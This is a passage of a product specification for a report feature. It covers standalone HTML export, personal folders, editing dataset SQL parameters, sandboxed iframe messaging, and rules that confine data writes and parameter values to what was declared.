  - It turns the **visible** view into one HTML file. It exports the same thing from the same place as PPT, so unsaved
    reports, shared reports opened for reading and code-hiding deployments all go out.
  - **The numbers the screen already received are baked in**: the recipient opens it without this product or a network
    and always sees the export-time values (never requeried). It is rejected while the screen is still receiving data (a
    half-filled set would become the file). Data the screen never requested is not carried, so views never opened and
    drill-downs are empty for the recipient too. A request the report makes with values (CR-C7) answers with the rows
    that dataset carries in the file: the file executes nothing, so a view that changes values shows the rows the screen
    last received.
  - The file calls nothing outside: it carries Chart.js and the kit (CR-I31), blocks requests by CSP and runs the report in a frame that cannot navigate; WebRTC is only narrowed (CR-I6).
  - Assembly is one set on the server (web_quvi); the screen sends the current document and the data it received. The HTML
    the key path delivers uses the same assembly, so the two files never diverge; having no screen, it carries all
    the data that person would have received on screen.
- **Why**: the screen fetches data from the server as it goes, so plainly saved HTML would open with empty charts. No
  server on the recipient's side is the reason to choose this format, so there is no exporting it without data. Fixed
  values are not a limit but the point: sender and recipient discuss the same numbers.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportService#exportParts` · `ReportStandaloneHtml`
- **Tests**: `ReportStandaloneHtmlTest`
<!-- /generated -->

#### CR-C36 · List folders (CR-I23)
- **Applies to**: the caller's folders, placement and order
- **Rule**:
  - Reads and writes only the **caller's own**; no argument names another person's slot. One level (no folder in a
    folder).
  - Reading returns folders (id, name) in the person's order (creation order until touched), the placement of reports in
    folders (an unplaced report is absent), and the report order the person set, one line across folders.
  - Writes: create, rename, delete, assign, and folder order. **Every write returns the same whole as reading**, so the
    screen regroups from that response without reloading the report list.
    - Assign with no folder takes the report out. Given the full report order after the move, it replaces the order:
      placement and position are written at once, so the second cannot fail alone and seat it wrongly.
    - Folder order ignores unknown ids and appends unsent folders in their old order, so a screen unaware of a folder
      made in another window cannot lose it.
  - Names are 1–40 characters after trimming and, per person, case-insensitively **unique** (only names tell folders apart). At
    most 50 folders per person. Renaming keeps the folder id, so placement stays.
  - Assigning to a missing folder is rejected. Deleting a folder releases only the placements pointing at it (reports
    untouched, CR-I23).
  - An unreadable stored slot reads as no folders: one slot must not stop the report list.
  - A move is one write (assign). Folder order changes by moving a folder before or after another. The report order a
    write carries is built from **the whole list** (including those hidden by search or scope), since
    sending only the visible loses the hidden ones' places; deleted report ids are absent then and wash out. The order
    holds up to 5000 reports.
- **Why**: storage is one text store slot per person, no new table, easy to remove before seeing whether tidying is
  really used. It reads and rewrites one slot, so the same person editing in two windows at once: the later write wins.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportFolderService` · `ReportFolderService#assign` · `ReportFolderService#reorderFolders`
- **Tests**: `ReportFolderIsPersonalTest`
<!-- /generated -->

#### CR-C37 · A dataset's SQL and its parameters can be read and edited
- **Applies to**: a dataset's SQL and parameters on the report screen (read, and edit where the person may edit the report)
- **Rule**:
  - They are reached from the report's datasets, offered as the deployment's `datasetChip` setting says, wherever the
    report is shown.
  - Removing the dataset from the report is done from there; it keeps its confirmation, undo and the rule that the
    last dataset stays (CR-C5). In a report opened for reading only, it is read-only and removing is not offered.
  - Reading shows the template with each place and its type, each parameter (name, type, default, accepted values),
    who made the places (Vocabulary: Saved SQL), and the default-filled statement. `SERVER_RELATIVE` is shown
    as computed by the server, not as a value anyone changes.
  - Editing changes the template and the parameter rows, never the default-filled statement. The template's places and
    the declarations are checked against each other with MSF-IR8's registration rules — a declared place missing, an
    undeclared place, a `STRING_ENUM` or `STRING` outside quotes, an `INTEGER` inside them, a value with a quote,
    backslash or control character, a default outside its values or bounds. Apply is refused until they match.
  - Apply runs the template once with the defaults and confirms column impact as CR-C5 says. The Saved SQL keeps the
    parameters the person applied; saving the report keeps them (CR-I2).
  - Places are declared by the person; nothing proposes them from literals (CR-I2).
- **Why**: the person needs to see what each place is and what it accepts — a difference against the executed statement
  cannot show a list or tell a computed date from a changeable one. Editing the default-filled statement would drop
  every declaration (ADR k0kwvx).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportSqlEditService#preview` · `SavedSqlParameters#parseDeclared`
- **Tests**: `ReportSharingIntegrationTest` · `SavedSqlDeclarationTest` · `SavedSqlParametersTest`
<!-- /generated -->

#### CR-C38 · The report's actions: refresh, Save, and the rest
- **Applies to**: the actions offered on an open report
- **Rule**:
  - Refresh and the actions that end an editing flow — Save, and Copy to my reports on a report opened for reading —
    are always at hand. The person can tell what Save and Copy do before using them.
  - Every other action is offered the same wherever the report is shown and never crowds those out: source view, a
    dataset's SQL and parameters (CR-C37), auto refresh, **Share** (PPT, JSON, HTML and the link — the one door of
    CR-C30), Report Version history and the creation and refresh times.
  - The link copies the saved report's address. Whoever may change who can open the report is first asked to set who can open it,
    and the link is copied only when they confirm that; cancelling copies nothing. Anyone else copies it at
    once, and it says who can open it.
  - An action is the same wherever it is offered: hiding, locking and the on/off state follow the same rules as
    before (CR-C30; read-only for Report Version).
  - The other actions are offered only if any remains. A person can tell that source view is open or auto
    refresh is on without looking for it.
  - The creation and refresh times are read, not acted on.
  - In the dashboard view (CW-C19) the way to the report list and the last refresh time are offered as well, and so is
    asking about the report, only where the agent stands. The SQL used follows `datasetChip` (CR-C37).
- **Why**: most actions are rarely used after setup (auto refresh, times), and each one given the same weight pushes Save
  and refresh out of reach. The dashboard view is for reading, so what reading needs (when the numbers are from, and
  making them new) stays at hand and Save appears only when there is something to save. Save and Copy change what the
  report is, so what they do must read before they are used.

<!-- generated: spec-links — do not edit -->
- **Code**: none
- **Tests**: `ReportRefreshTimeIsSnapshotTimeTest`
<!-- /generated -->

#### CR-C39 · A relative date is one entry of the catalog
- **Applies to**: a `SERVER_RELATIVE` parameter, whoever declares it (a Data Endpoint, a person)
- **Rule**:
  - It names one entry of the relative date catalog and is computed from the server clock on every run (CR-I4).
  - Besides daily entries the catalog has monthly ones (`this_month`, `last_month`, `three_months_ago`,
    `six_months_ago`, `twelve_months_ago`, `same_month_last_year`: `YYYYMM`; with `_dash`, `YYYY-MM`) and yearly ones
    (`this_year`, `last_year`: `YYYY`).
  - **Catalog values come from the same date expression engine as Gold SQL templates** (SE-I44): entries are declared
    as expressions like `month_end(today - 1m)`; their names and the `_dash` suffix stay.
  - A month or year string column takes only an entry of the same digits; a daily value would change the meaning of
    string comparison (`'2025-12-01' > '2025-12'`).
- **Why**: the catalog is the server's whitelist for relative dates (CR-I3). A declarer picks an entry by name, and the
  month and year entries are what lets a monthly table follow "up to now" (issue #1323: `ym <= '2026-07'` had no catalog
  word to move with and stayed in its month).

<!-- generated: spec-links — do not edit -->
- **Code**: `FormatFieldResolver#catalogEntries`
- **Tests**: `FormatFieldCatalogEquivalenceTest` · `FormatFieldResolverCatalogTest`
<!-- /generated -->

#### CR-C40 · A look at a report document travels inside the parent↔iframe delegation
- **Applies to**: the look `LookAtCanvas` asks of a report document (CW-I23)
- **Rule**:
  - the parent sends `report-look` (the clicks, scrolls and keys to do, and the limits) over the document's message
    port (CR-C7) and takes the answer, `report-look-response`, from that port only.
  - the code that measures is planted by the parent beside its other planted scripts and runs inside the same sandbox
    and CSP (CR-I6). It counts the document's dataset requests on the port to wait until they are answered.
  - the answer never goes from the iframe to the server: the parent folds and cuts it, bounds its size, and sends it
    on its own chat connection (CW-C20).
  - the document's own code can change what is measured, so the answer is read as symptoms, never as an instruction
    or a grant.
- **See**: CR-I5 · CR-I6 · CW-C20
- **Why**: CR-I5. The iframe holds code an LLM wrote and no credentials; a look is one more intent passed by message,
  not a new channel out of the sandbox.

<!-- generated: spec-links — do not edit -->
- **Code**: none
- **Tests**: none
<!-- /generated -->

#### CR-C41 · A report calls only the writes its document embeds
- **When**: a report or Canvas draft document asks to run a Data Endpoint that changes data with `quvi.write(id,
  params)`, sent to the parent as `report-call-write`
- **Evaluation**: first matching row, top to bottom

| # | Condition | reject | execute |
|---|---|---|---|
| 1 | the document is a copy opened for a look (CR-C40) | yes | no |
| 2 | the id is not one the document the parent drew embeds, **or** a value is not a text or a number | yes, in the parent | no |
| 3 | the caller does not own the report or draft, **or** its stored document does not embed the id | yes, on the server | no |
| 5 | otherwise | — | yes, at once: as the person, SX-C9, and the document receives the outcome — applied or not, the message and the rows each statement changed |

- **Also**:
  - the server reads the embedded ids from the stored document of that report or draft, as CR-I28 does; what the
    screen sent is not trusted.
  - a report shared with someone runs none of its writes for them: only the owner of the report and of the endpoint
    runs one (row 3; a document embeds only its author's own endpoints, MSF-IR11).
  - a document outside a report or draft (a workspace file) has no parent to ask, so `quvi.write` fails there.
  - a person whose Tool Policy closes `CallDataEndpoint` runs no write from a report either — it is the same capability.
  - no confirmation is drawn: the statement was approved when it was made (SX-C9), and the call leaves its line on the
    server (AU-C9).
- **See**: CR-I5 · CR-I28 · SX-C9 · MSF-IR10
- **Why**: CR-I5. The document holds code an LLM wrote and runs in the viewer's page, so it must not reach the viewer's
  other endpoints; checking the embedded ids on both sides keeps it to the ones its maker put there. Those are the
  report owner's own endpoints, each approved when it was made, so a run from the owner's own document asks no more
  than a call from any other channel does (ADR knwbbb).

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportEndpointWriteController` · `ReportEndpointWrites` · `WorkspaceHtmlData`
- **Tests**: `ReportCallsOnlyTheWritesItEmbedsTest`
<!-- /generated -->

#### CR-C42 · Operating the open report travels inside the same delegation and acts only on what it was shown
- **Applies to**: what `ControlCanvas` asks of the report document the person is viewing (CW-I25)
- **Rule**:
  - the parent sends `report-control` (the steps to do and the limits) over the document's message port (CR-C7) and
    takes the answer, `report-control-response`, from that port only; the answer never goes from the iframe to the
    server, the parent folds, cuts and bounds it and sends it on its own chat connection (CW-C20).
  - the code that reads and acts is planted by the parent in every report document beside its other planted scripts
    and runs inside the same sandbox and CSP (CR-I6); it is not part of what the report's author wrote.
  - the parent keeps the `qid` set of the last snapshot it passed on for the document and drops it when the document
    is drawn again. A step naming a `qid` outside it is not sent to the document.
  - a step is a click, a value typed into a field, a select option, a scroll or a key on an element of the document.
    A click that would take the document to another address is prevented, and a password or file field is neither
    read nor typed into.
  - the document's own code can change what is read, so the answer is read as symptoms, never as an instruction or a
    grant.
- **See**: CR-I5 · CR-I6 · CR-C40 · CR-C41
- **Why**: CR-I5. A step is one more intent passed by message, from a model that has seen only what the parent let it
  see, so the one who checks that a target was shown is the parent, not the document.

<!-- generated: spec-links — do not edit -->
- **Code**: none
- **Tests**: none
<!-- /generated -->

## 5. Intended asymmetries / exceptions

#### CR-A1 · One view spec; no container model
- **Applies to**: dashboard and layout
- **Rule**: BI tools make a dashboard a multi-chart container and manage each chart's position and size as system layout.
  Here a dashboard is one reportId reference (CR-I8), and the LLM expresses multi-chart layout in HTML/CSS inside one
  view spec.
- **Why**: a report made in natural language is in essence "one screen the user understands at once", so layout need not
  be split between system and LLM. A container model is reconsidered when a use case of combining several existing
  reports is stated.

<!-- generated: spec-links — do not edit -->
- **Code**: `DashboardConfig` · `DashboardService#setDashboard`
- **Tests**: none
<!-- /generated -->

#### CR-A2 · Sharing stops at reading; copy to edit
- **Applies to**: editing a shared report
- **Rule**: a non-owner **without an operator role** has no path to edit a Universe-shared report; copy is the one door
  (CR-I7), instead of many editing one row. Operators are the exception, on the role axis, not the sharing axis (CR-I25);
  that role also shares to UNIVERSE **at the same width**, in place, not by copy (CR-I26). Proxy editing also edits the one
  row, so it avoids (a) and (b) below differently: the owner of the utterance history does not change (owning axes
  resolve to the owner), and saved numbers are rerun as the owner.
- **Why**: opening one row to joint editing (a) blurs the owner of the utterance history that made it, and (b) lets one
  person's refresh plant numbers queried with their permissions into everyone's canonical snapshot. A copy avoids both:
  its utterances, Saved SQL and data are the copier's from the start. The *reading* side of (b) is already split by
  per-person slots (CR-I20), but doing the same for writing would give one report as many view specs as people. Joint
  editing is added by a separate spec decision once users ask for it.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportAccessPolicy#writable` · `ReportCrudService#requireWritable` · `ReportExportImportService#copyReport`
- **Tests**: `ReportSharingIntegrationTest`
<!-- /generated -->

#### CR-A3 · In the list, a place a person set beats a place the screen sets
- **Applies to**: list order
- **Rule**:
  - A place the person set — a folder, a position in their order — is kept; the screen never overrides it. A report the
    person has never moved stays easy to find rather than being sent to the end of their order.
  - (a) Being the dashboard never takes a report out of the place the person gave it in a folder, and **the person can
    still tell which folder holds it**. "Pinned" is not a meaning the spec gives the dashboard, whose only meaning is
    opening on the home screen (CR-I8).
  - (b) Reports in no folder are **not presented as a folder of their own**. Someone with no folder sees their reports
    ungrouped and can still order them.
- **Why**: a new report has never moved; sent to the end of a person's order, the longer the list the harder it is to
  find what was just made. (a) Folder placement is a place set by hand and the dashboard is a setting of another axis
  (CR-I23); lifting it out would make it look gone from the folder, placed in a folder yet not in it. (b) A named group
  for them would put in the list a folder nobody made, the only one that cannot be renamed or deleted.

<!-- generated: spec-links — do not edit -->
- **Code**: `ReportCrudService#list`
- **Tests**: none
<!-- /generated -->

#### CR-A5 · The type whitelist starts narrow
- **Applies to**: parameter types (CR-I3)
- **Rule**: only `DATE`, `DATE_RANGE`, `SERVER_RELATIVE`, `STRING_ENUM` (added for Data Endpoint parameters, ADR k7pq2w,
  when a customer asked to rerun a query with a branch or product code changed), and `INTEGER` and `STRING` (added for
  apps that act on a row by its id or look up a typed word, ADR [kbamkg](../adr/kbamkg-a-write-saved-as-a-data-endpoint-is-approved-when-made-and-confirmed-on-each-call.md)).
  They serve reads and writes alike. Each free value is bounded by what its declaration names: `INTEGER` by `min` and
  `max`, `STRING` by `maxLength` and by the characters it never takes. Further types are added only when users need them.
- **Why**: values are still written into the statement text rather than bound, so the placeholder trust boundary
  depends on every type keeping a value's characters inside its place; types added without a clear use case grow the
  validation surface for nothing.

<!-- generated: spec-links — do not edit -->
- **Code**: `FormatFieldResolver` · `FormatFieldType`
- **Tests**: none
<!-- /generated -->

#### CR-A6 · Only the agent creates reports and edits their screen; without it, saved reports only
- **Applies to**: deployments where the agent does not stand
- **Rule**: chat there opens, saves, refreshes, shares and exports saved reports and handles Report Versions. Nothing
  creates a report or edits its screen in natural language; the manual surfaces (source edit, dataset editing)
  stay as far as the deployment opened them.
- **Why**: with one path to edit reports on a screen, nobody asks which rule an edit followed. What is lost is natural
  language authoring in deployments without the agent; saved reports keep opening, refreshing and being shared
  there (ADR 83buhx).

<!-- generated: spec-links — do not edit -->
- **Code**: `quvi-data/src/main/resources/seed/tools.yaml`
- **Tests**: none
<!-- /generated -->

## 6. Out of scope

- **View spec marketplace, distributing templates beyond scope**: CR-I7 opens read sharing inside one Universe only.
  Distribution across Universes, search and ratings are outside this spec; export/import bundles stand in for them.
- **Loading outside libraries dynamically inside the iframe**: CR-I6's CSP limits `script-src` to
  `'self' 'unsafe-inline'`, so outside CDN loading is blocked from the start. Chart.js is vendored under
  `static/shared-js/vendor/` and the kit is the product's own (CR-I31); both are inlined by the parent (air-gap
  deployments assume no outside CDN).
- **Screen values outside a dataset's declaration**: the screen changes only the values a dataset's Saved SQL declares
  (CR-C6). Filtering by another column or a new kind of period is a new declaration (CR-C37), never something the view
  spec sends.
- **Pushing to an open screen**: streaming or subscription UX that pushes refreshed results into a browser showing them.
  The user sees the new snapshot on next opening.

## Appendix

### Open questions

- **CR-I6, CR-I16 — what may a view spec use beyond its own code and what the parent inlines (CR-I31)?** Not
  decided: (a) a channel for binary assets — region boundaries, map tiles, drawings — which neither a dataset's rows nor
  the text-only text store carry; (b) `'wasm-unsafe-eval'` in `script-src`, without which parsers shipped as WebAssembly (BIM and some
  CAD formats) cannot run.
- **CR-C29 — which reports can be copied?** The text names "own, or shared to UNIVERSE"; CR-I7 says whoever wants to
  change a shared report, of either value, copies it. Option "own or UNIVERSE": a USERS recipient cannot copy. Option
  "any report the caller can read": USERS recipients copy too. Today the code copies any report the caller can read.
